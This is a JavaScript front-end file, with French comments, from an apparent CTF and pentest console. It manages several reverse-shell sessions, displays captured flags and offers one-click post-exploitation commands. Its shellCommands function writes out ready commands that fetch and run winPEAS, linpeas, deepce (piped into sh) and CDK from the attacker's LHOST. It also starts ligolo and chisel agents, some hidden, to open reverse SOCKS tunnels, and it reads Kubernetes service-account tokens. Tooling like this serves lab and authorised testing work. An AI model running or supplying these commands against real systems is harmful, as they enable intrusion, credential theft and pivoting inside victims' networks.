// Shells reçus : plusieurs sessions en parallèle.
"use strict";

// ── Shells reçus : plusieurs sessions en parallèle ────────────────────────────
// Chaque job de shell (listener, evil-winrm) est une session nommable. Une seule
// est « active » : c'est elle que visent les boutons « Lancer » des panneaux
// (secrets post-exploit, rapatriement de fichier). Quand un shell tombe, le
// serveur bascule l'active sur une session encore en vie.
const SHELL_TOOLS = new Set([
  "listener", "ssh-client", "ssh-key", "evil-winrm", "evil-winrm-hash",
  "impacket-psexec", "impacket-psexec-hash", "impacket-wmiexec", "impacket-wmiexec-hash", "impacket-smbexec",
]);
const SH = { list: [], active: "", alive: 0, port: 0 };
const STDIN_HIST = {};
let ptyResizeTimer = null;

const shellOf = (id) => SH.list.find((s) => s.id === id) || null;
const activeShell = () => { const s = shellOf(SH.active); return s && s.alive ? s : null; };
const viewedShell = () => { const s = shellOf(S.job); return s && s.alive ? s : null; };
const shellOs = () => (viewedShell() || activeShell() || { os: localStorage.getItem("chocoshellos") || "linux" }).os;

function applyShells(view) {
  SH.list = view.sessions || []; SH.active = view.active || "";
  SH.alive = view.alive || 0; SH.port = view.next_port || 0;
  renderShells();
  // Panneaux ouverts (secrets, butin) : leur bouton « Lancer » apparaît dès qu'un
  // shell arrive et disparaît quand le dernier tombe. Les blocs retirés du DOM
  // sont oubliés au passage.
  SH.hooks = (SH.hooks || []).filter((x) => x.el.isConnected);
  for (const x of SH.hooks) { try { x.fn(); } catch { /* un panneau ne doit pas bloquer les autres */ } }
}

function onShells(el, fn) { (SH.hooks = SH.hooks || []).push({ el, fn }); }

async function refreshShells() {
  const ws = S.ws;
  if (!ws) return;
  let view = { sessions: [], active: "", alive: 0 };
  try { view = await api(`/api/workspaces/${ws}/shells`); } catch { /* aucun shell à montrer */ }
  if (S.ws === ws) applyShells(view);
}

function sendStdin(data) {
  if (!S.job || !sock || sock.readyState !== 1) return;
  sock.send(JSON.stringify({ type: "stdin", job: S.job, data }));
}

function sendPtyResize() {
  if (!S.job || !sock || sock.readyState !== 1) return;
  const job = S.jobs.find((j) => j.id === S.job);
  if (!job || job.status !== "running") return;
  const { rows, cols } = consoleSize();
  sock.send(JSON.stringify({ type: "resize", job: S.job, rows, cols }));
}

function schedulePtyResize() {
  clearTimeout(ptyResizeTimer);
  ptyResizeTimer = setTimeout(sendPtyResize, 120);
}

// Envoie dans la session **active**, même si la console regarde un autre job.
function sendToShell(data) {
  const s = activeShell();
  if (!s) { toast("Aucun shell en vie : lance un listener et attends la connexion", true); return null; }
  if (!sock || sock.readyState !== 1) { toast("Connexion temps réel fermée : réessaie dans un instant", true); return null; }
  sock.send(JSON.stringify({ type: "stdin", job: s.id, data }));
  return s;
}

async function selectShell(id) {
  const s = shellOf(id);
  if (s && s.alive && id !== SH.active) {
    try { applyShells(await api(`/api/workspaces/${S.ws}/shells/active`, { method: "POST", body: { job: id } })); }
    catch (e) { toast(e.message, true); }
  }
  await selectJob(id);
  renderShells();
}

async function renameShell(s) {
  const name = prompt("Nom de cette session (vide : nom automatique)", s.named ? s.name : "");
  if (name === null) return;
  try { applyShells(await api(`/api/workspaces/${S.ws}/shells/name`, { method: "POST", body: { job: s.id, name } })); }
  catch (e) { toast(e.message, true); }
}

async function setShellOs(s, os) {
  localStorage.setItem("chocoshellos", os);
  try { applyShells(await api(`/api/workspaces/${S.ws}/shells/os`, { method: "POST", body: { job: s.id, os } })); }
  catch (e) { toast(e.message, true); }
  renderShellTools(S.jobs.find((j) => j.id === S.job));
}

async function shellHistoryDialog(s) {
  const body = $("#shell-hist-body");
  body.replaceChildren(h("p", { class: "muted" }, "Chargement…"));
  const dlg = $("#dlg-shell-hist");
  if (!dlg.open) dlg.showModal();
  try {
    const data = await api(`/api/workspaces/${S.ws}/shells/${s.id}/history`);
    const upgrades = data.upgrade || [];
    const hist = [...(data.history || [])].reverse();
    body.replaceChildren(
      h("div", { class: "panel" },
        h("h4", {}, `Stabilisation / upgrade TTY (${s.name} · ${s.os})`),
        h("ul", { class: "cmds" }, upgrades.map((u) => h("li", {},
          h("strong", { class: "small" }, u.label),
          h("code", {}, u.cmd),
          h("button", { class: "ghost small", onclick: () => copy(u.cmd) }, "Copier"),
          s.alive ? h("button", { class: "small", onclick: () => { sendStdin(u.cmd + "\n"); toast(`Envoyé : ${u.label}`); dlg.close(); } }, "Envoyer") : null)))),
      h("div", { class: "panel" },
        h("h4", {}, `Historique des commandes (${hist.length})`),
        hist.length
          ? h("ul", { class: "cmds" }, hist.map((e) => h("li", {},
              h("span", { class: "badge" }, e.ok ? "ok" : (e.timed_out ? "timeout" : "err")),
              h("code", {}, e.cmd),
              h("span", { class: "muted small" }, `${e.elapsed_ms || 0} ms`),
              h("button", { class: "ghost small", onclick: () => copy(e.cmd) }, "Copier"),
              s.alive ? h("button", { class: "ghost small", onclick: () => { sendStdin(e.cmd + "\n"); dlg.close(); } }, "Relancer") : null)))
          : h("p", { class: "muted small" }, "Aucune commande enregistrée via exec sur cette session pour l'instant.")));
  } catch (e) {
    body.replaceChildren(h("p", { class: "error" }, e.message));
  }
}

function showFlagBanner(msg) {
  const box = $("#flag-banner");
  if (!box || !msg || !msg.flag) return;
  const label = msg.label || (msg.kind === "root" ? "root.txt" : msg.kind === "user" ? "user.txt" : "Flag CTF");
  box.hidden = false;
  box.replaceChildren(...[
    h("span", {}, msg.noted ? `🏁 ${label} noté dans le journal : ` : "🏁 Est-ce un flag ? "),
    h("code", {}, msg.flag),
    msg.noted ? null : h("button", { class: "small", onclick: async () => {
      try {
        await api(`/api/workspaces/${S.ws}/journal`, {
          method: "POST",
          body: { kind: "flag", text: label, detail: msg.flag, phase: msg.kind === "root" ? "post" : "access", job: msg.job || "" },
        });
        toast(`Flag ${label} enregistré dans le journal`);
        box.hidden = true;
        await refreshState();
      } catch (e) { toast(e.message, true); }
    } }, "🏁 Enregistrer le flag"),
    h("button", { class: "ghost small", onclick: () => copy(msg.flag) }, "Copier"),
    h("button", { class: "ghost small", onclick: () => { box.hidden = true; }, title: "Fermer" }, "✕")].filter(Boolean));
}

function newListener() {
  const tool = S.reg.tools.find((t) => t.id === "listener");
  if (!tool) return toast("Outil « listener » introuvable", true);
  // Port déjà pris par un listener en écoute : on propose le suivant (4445, 4446…)
  runDialog(tool, SH.port ? { lport: String(SH.port) } : {});
}

function renderShells() {
  const box = $("#shells");
  box.hidden = !SH.list.length;
  if (!SH.list.length) { box.replaceChildren(); return; }
  const cur = shellOf(S.job);
  const chips = SH.list.map((s) => h("button", { type: "button",
    class: `shell-chip${s.id === S.job ? " viewed" : ""}${s.alive ? "" : " dead"}${s.active ? " target" : ""}`,
    title: `${s.alive ? "Shell en vie" : "Shell terminé (" + s.status + ")"} · ${s.tool_name}`
      + `${s.port ? " · port " + s.port : ""}${s.host ? " · " + s.host : ""}`
      + `${s.active ? "\nCible des boutons « Lancer »" : ""}\n${s.command}`,
    onclick: () => selectShell(s.id) },
    h("span", { class: "dot" }), s.name, s.os === "windows" ? " 🪟" : ""));
  const osBtn = (os, label) => h("button", { type: "button", class: `seg-btn${cur && cur.os === os ? " active ctf" : ""}`,
    onclick: () => setShellOs(cur, os) }, label);
  box.replaceChildren(...[
    h("span", { class: "muted small" }, `Shells (${SH.alive} en vie)`),
    ...chips,
    h("button", { type: "button", class: "ghost small", title: "Nouveau listener (port libre proposé) : un shell de plus, en parallèle",
      onclick: newListener }, "+ Shell"),
    cur ? h("button", { type: "button", class: "ghost small", title: "Nommer cette session (« conteneur web », « DC01 »)",
      onclick: () => renameShell(cur) }, "✏️ Nommer") : null,
    cur ? h("button", { type: "button", class: "ghost small", title: "Historique des commandes et upgrade TTY",
      onclick: () => shellHistoryDialog(cur) }, "📜 Historique / TTY") : null,
    cur ? h("span", { class: "seg" }, osBtn("linux", "Linux"), osBtn("windows", "Windows")) : null,
    h("span", { class: "muted small" }, activeShell() ? `« Lancer » → ${activeShell().name}` : "aucun shell en vie"),
  ].filter(Boolean));
}

function consoleSize() {
  const c = $("#console");
  const probe = h("span", {}, "M".repeat(20)); c.append(probe);
  const w = probe.getBoundingClientRect().width / 20 || 8, hgt = probe.getBoundingClientRect().height || 18;
  probe.remove();
  return { cols: Math.max(80, Math.floor((c.clientWidth - 16) / w)), rows: Math.max(24, Math.floor((c.clientHeight - 16) / hgt)) };
}

function shellCommands() {
  const lh = S.state.lhost || S.lhost || "LHOST", port = S.reg.defaults.http_port || "8000";
  const base = `http://${lh}:${port}`;
  const ligoloPort = S.reg.defaults.ligolo_port || "11601", chiselPort = S.reg.defaults.chisel_port || "8080",
    socksPort = S.reg.defaults.socks_port || "1080";
  const { rows, cols } = consoleSize();
  // Un tunnel ne se termine jamais : au premier plan il garderait le shell. Son début de journal dit s'il est connecté.
  const background = (program, args) => `{ nohup ${program} ${args} >${program}.log 2>&1 & sleep 2; cat ${program}.log; }`;
  if (shellOs() === "windows") return [
    ["Qui suis-je", "whoami /all & hostname & ipconfig", "Utilisateur, privilèges (SeImpersonate…), réseau"],
    ["PowerShell", "powershell -nop -ep bypass", "Passer de cmd à PowerShell"],
    ["Tâches planifiées", `schtasks /query /fo csv /v | findstr /v /i /l "\\\\Microsoft\\\\Windows"`,
      "Tâches hors Windows, avec leur commande et leur compte. Vérifie ensuite avec icacls si tu peux modifier le programme lancé"],
    ["winPEAS", `powershell -c "iwr -UseBasicParsing ${base}/winPEASx64.exe -OutFile $env:TEMP\\wp.exe; & $env:TEMP\\wp.exe"`,
      `Télécharge winPEAS depuis « Servir linpeas/winpeas » (${base}) et le lance`],
    ["ligolo agent", `powershell -c "iwr -UseBasicParsing ${base}/agent.exe -OutFile $env:TEMP\\agent.exe; `
      + `Start-Process -WindowStyle Hidden $env:TEMP\\agent.exe '-connect ${lh}:${ligoloPort} -ignore-cert'"`,
      `Télécharge l'agent ligolo-ng (agent.exe dans le dossier servi, ${base}) et se connecte directement à ligolo-proxy `
      + `(déjà lancé dans l'onglet Pivot). Dans sa console : session, puis « ip route add <sous-réseau> dev ligolo »`],
    ["chisel client", `powershell -c "iwr -UseBasicParsing ${base}/chisel.exe -OutFile $env:TEMP\\chisel.exe; `
      + `Start-Process -WindowStyle Hidden $env:TEMP\\chisel.exe 'client ${lh}:${chiselPort} R:${socksPort}:socks'"`,
      `Télécharge le client chisel (chisel.exe dans le dossier servi, ${base}) et ouvre un tunnel SOCKS inversé vers `
      + `ton chisel-server (déjà lancé dans l'onglet Pivot) : proxy sur 127.0.0.1:${socksPort} côté attaquant`],
    ["Ctrl-C", "\x03", "Envoie Ctrl-C au programme en cours"],
  ];
  return [
    ["1. PTY python3", `python3 -c 'import pty; pty.spawn("/bin/bash")'`, "Vrai terminal : su, sudo, ssh deviennent utilisables"],
    ["PTY script", "script -qc /bin/bash /dev/null", "Si python3 n'est pas sur la cible"],
    ["2. TERM + taille", `export TERM=xterm-256color SHELL=/bin/bash; stty rows ${rows} cols ${cols}`, "Couleurs, clear, nano/vim à la bonne taille (après le PTY)"],
    ["Qui suis-je", "id; hostname; uname -a; (ip -br a || ifconfig) 2>/dev/null; sudo -n -l 2>/dev/null", "Utilisateur, groupes, noyau, réseau, sudo sans mot de passe"],
    ...(S.reg.shell_extra || []),
    ["linpeas", `(curl -fso /tmp/linpeas.sh ${base}/linpeas.sh || wget -qO /tmp/linpeas.sh ${base}/linpeas.sh) && chmod +x /tmp/linpeas.sh`
      + ` && echo '[+] pret, a lancer : /tmp/linpeas.sh' || echo '[!] echec du telechargement : ${base}/linpeas.sh'`,
      `Télécharge linpeas dans /tmp depuis « Servir linpeas/winpeas » (${base}) et le rend exécutable, sans le lancer. Tape ensuite /tmp/linpeas.sh (ou sh /tmp/linpeas.sh si /tmp est monté noexec), puis filtre avec Importants`],
    ["linux-exploit-suggester", `(curl -fso /tmp/les.sh ${base}/les.sh || wget -qO /tmp/les.sh ${base}/les.sh) && chmod +x /tmp/les.sh`
      + ` && echo '[+] pret, a lancer : /tmp/les.sh' || echo '[!] echec du telechargement : ${base}/les.sh'`,
      `Télécharge linux-exploit-suggester dans /tmp depuis « Servir linpeas/winpeas » (${base}, ajoute les.sh à côté) et le rend exécutable, sans le lancer. Tape ensuite /tmp/les.sh : il confronte uname -r aux CVE noyau connues (plus fiable qu'un uname -r comparé à la main, qui ignore les correctifs backportés par la distro)`],
    ["Conteneur ?", "ls -la /.dockerenv 2>/dev/null; grep -qaE 'docker|kubepods|containerd' /proc/1/cgroup && echo '[!] dans un conteneur'; "
      + "ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null; ls /var/run/secrets/kubernetes.io/serviceaccount 2>/dev/null && echo '[!] pod Kubernetes'; "
      + "capsh --print 2>/dev/null | grep -i current; env | grep -i kube",
      "Docker ou Kubernetes ? Socket Docker monté, jeton de compte de service, capacités (cap_sys_admin = évasion probable)"],
    ["deepce", `(curl -s ${base}/deepce.sh || wget -qO- ${base}/deepce.sh) | sh`,
      `Évasion de conteneur Docker : télécharge deepce.sh depuis « Servir linpeas/winpeas » (${base}) et le lance`],
    ["CDK", `(curl -so /tmp/cdk ${base}/cdk || wget -qO /tmp/cdk ${base}/cdk) && chmod +x /tmp/cdk && /tmp/cdk evaluate`,
      `Docker et Kubernetes : CDK (binaire « cdk » dans le dossier servi, ${base}) cherche les failles du conteneur`],
    ["Jeton K8s", "cat /var/run/secrets/kubernetes.io/serviceaccount/token; echo; cat /var/run/secrets/kubernetes.io/serviceaccount/namespace",
      "Jeton du compte de service du pod : colle-le dans « API Kubernetes (kubectl) » (Énumération) pour voir ses droits"],
    ["ligolo agent", `(curl -fso /tmp/agent ${base}/agent || wget -qO /tmp/agent ${base}/agent) && chmod +x /tmp/agent`
      + ` && ${background("/tmp/agent", `-connect ${lh}:${ligoloPort} -ignore-cert`)} || echo '[!] echec du telechargement : ${base}/agent'`,
      `Télécharge l'agent ligolo-ng (binaire « agent » dans le dossier servi, ${base}) et se connecte directement à `
      + `ligolo-proxy (déjà lancé dans l'onglet Pivot), en arrière-plan : ton shell reste libre. Dans sa console : session, puis « ip route add <sous-réseau> dev ligolo »`],
    ["chisel client", `(curl -fso /tmp/chisel ${base}/chisel || wget -qO /tmp/chisel ${base}/chisel) && chmod +x /tmp/chisel`
      + ` && ${background("/tmp/chisel", `client ${lh}:${chiselPort} R:${socksPort}:socks`)} || echo '[!] echec du telechargement : ${base}/chisel'`,
      `Télécharge le client chisel (binaire « chisel » dans le dossier servi, ${base}) et ouvre un tunnel SOCKS inversé `
      + `vers ton chisel-server (déjà lancé dans l'onglet Pivot) : proxy sur 127.0.0.1:${socksPort} côté attaquant`],
    ["Ctrl-C", "\x03", "Envoie Ctrl-C (seulement après le PTY, sinon le shell meurt)"],
  ];
}

function renderShellTools(job) {
  const box = $("#shell-tools");
  const show = !!job && job.status === "running" && SHELL_TOOLS.has(job.tool);
  box.hidden = !show;
  if (!show) return;
  // Le choix Linux / Windows appartient à la session (barre « Shells » au-dessus) :
  // deux shells ouverts peuvent viser deux OS différents.
  box.replaceChildren(
    ...shellCommands().map(([label, cmd, why]) => h("button", { type: "button", class: "ghost small", title: `${why}\n\n${cmd === "\x03" ? "Ctrl-C" : cmd}`,
      onclick: () => { sendStdin(cmd === "\x03" ? "\x03" : cmd + "\n"); $("#stdin").focus(); } }, label)));
}

async function selectJob(id) {
  const ws = S.ws;
  S.job = id; renderJobs();
  const job = S.jobs.find((j) => j.id === id);
  $("#console-title").textContent = job ? job.command : id;
  const running = job && job.status === "running";
  $("#stdin-form").hidden = !running; $("#console-stop").hidden = !running;
  if (!running) {
    if ($("#pty-direct")) $("#pty-direct").checked = false;
    $("#console").classList.remove("pty-direct");
  }
  $("#console-ai").hidden = $("#console-triage").hidden = !aiOn();
  renderShellTools(job);
  renderShells();
  C.imp = jobImportant(job);
  // Ce qui arrive en direct pendant le chargement attend ici, puis complète le log (pos = position dans le fichier)
  const load = C.load = { queue: [] };
  let logText = running ? `$ ${job.command}\n` : "", size = 0;        // log pas encore créé
  try {
    const res = await fetch(`/api/workspaces/${ws}/jobs/${id}/log?raw=1`, { headers: { "X-Token": TOKEN } });
    if (res.ok) { logText = await res.text(); size = Number(res.headers.get("X-Log-Size")); }
  } catch { /* serveur injoignable : la suite viendra en direct */ }
  if (C.load !== load) return;
  C.load = null;
  if (S.job !== id || S.ws !== ws) return;
  consoleReset(logText);
  for (const m of load.queue) if (m.job === id && m.pos > size) consoleFeed(m.data);
  renderConsole(); scrollConsole(true);
  if (running) sendPtyResize();
}

function setupTerminalControls() {
  const keys = { tab: "\t", ctrlc: "\x03", ctrld: "\x04", ctrlz: "\x1a", clear: "\x0c" };
  document.querySelectorAll("#pty-bar [data-pty-key]").forEach((btn) => {
    btn.onclick = () => {
      const seq = keys[btn.dataset.ptyKey];
      if (seq) sendStdin(seq);
      ($("#pty-direct") && $("#pty-direct").checked ? $("#console") : $("#stdin")).focus();
    };
  });
  if ($("#pty-direct")) {
    $("#pty-direct").onchange = (ev) => {
      const on = ev.target.checked;
      $("#console").classList.toggle("pty-direct", on);
      if (on) $("#console").focus();
    };
  }
  $("#console").addEventListener("keydown", (ev) => {
    if (!$("#pty-direct") || !$("#pty-direct").checked || !S.job || $("#stdin-form").hidden) return;
    if (ev.ctrlKey && !ev.altKey && !ev.metaKey) {
      const k = ev.key.toLowerCase();
      if (k === "c") { ev.preventDefault(); sendStdin("\x03"); return; }
      if (k === "d") { ev.preventDefault(); sendStdin("\x04"); return; }
      if (k === "z") { ev.preventDefault(); sendStdin("\x1a"); return; }
      if (k === "l") { ev.preventDefault(); sendStdin("\x0c"); return; }
      return;
    }
    if (ev.metaKey || ev.altKey) return;
    const job = S.jobs.find((j) => j.id === S.job);
    const enter = job && job.pty ? "\r" : "\n";
    const map = { Enter: enter, Backspace: "\x7f", Tab: "\t", ArrowUp: "\x1b[A", ArrowDown: "\x1b[B", ArrowRight: "\x1b[C", ArrowLeft: "\x1b[D", Escape: "\x1b" };
    if (map[ev.key]) { ev.preventDefault(); sendStdin(map[ev.key]); }
    else if (ev.key.length === 1) { ev.preventDefault(); sendStdin(ev.key); }
  });
  $("#stdin").addEventListener("keydown", (ev) => {
    if (!S.job || (ev.key !== "ArrowUp" && ev.key !== "ArrowDown")) return;
    const st = STDIN_HIST[S.job];
    if (!st || !st.items.length) return;
    ev.preventDefault();
    if (ev.key === "ArrowUp") st.idx = Math.max(0, st.idx - 1);
    else st.idx = Math.min(st.items.length, st.idx + 1);
    $("#stdin").value = st.idx < st.items.length ? st.items[st.idx] : "";
  });
  $("#stdin-form").onsubmit = (e) => {
    e.preventDefault();
    const val = $("#stdin").value;
    if (S.job && val) {
      const st = (STDIN_HIST[S.job] ||= { items: [], idx: 0 });
      if (st.items[st.items.length - 1] !== val) st.items.push(val);
      if (st.items.length > 100) st.items.shift();
      st.idx = st.items.length;
    }
    sendStdin(val + "\n");
    $("#stdin").value = "";
  };
}
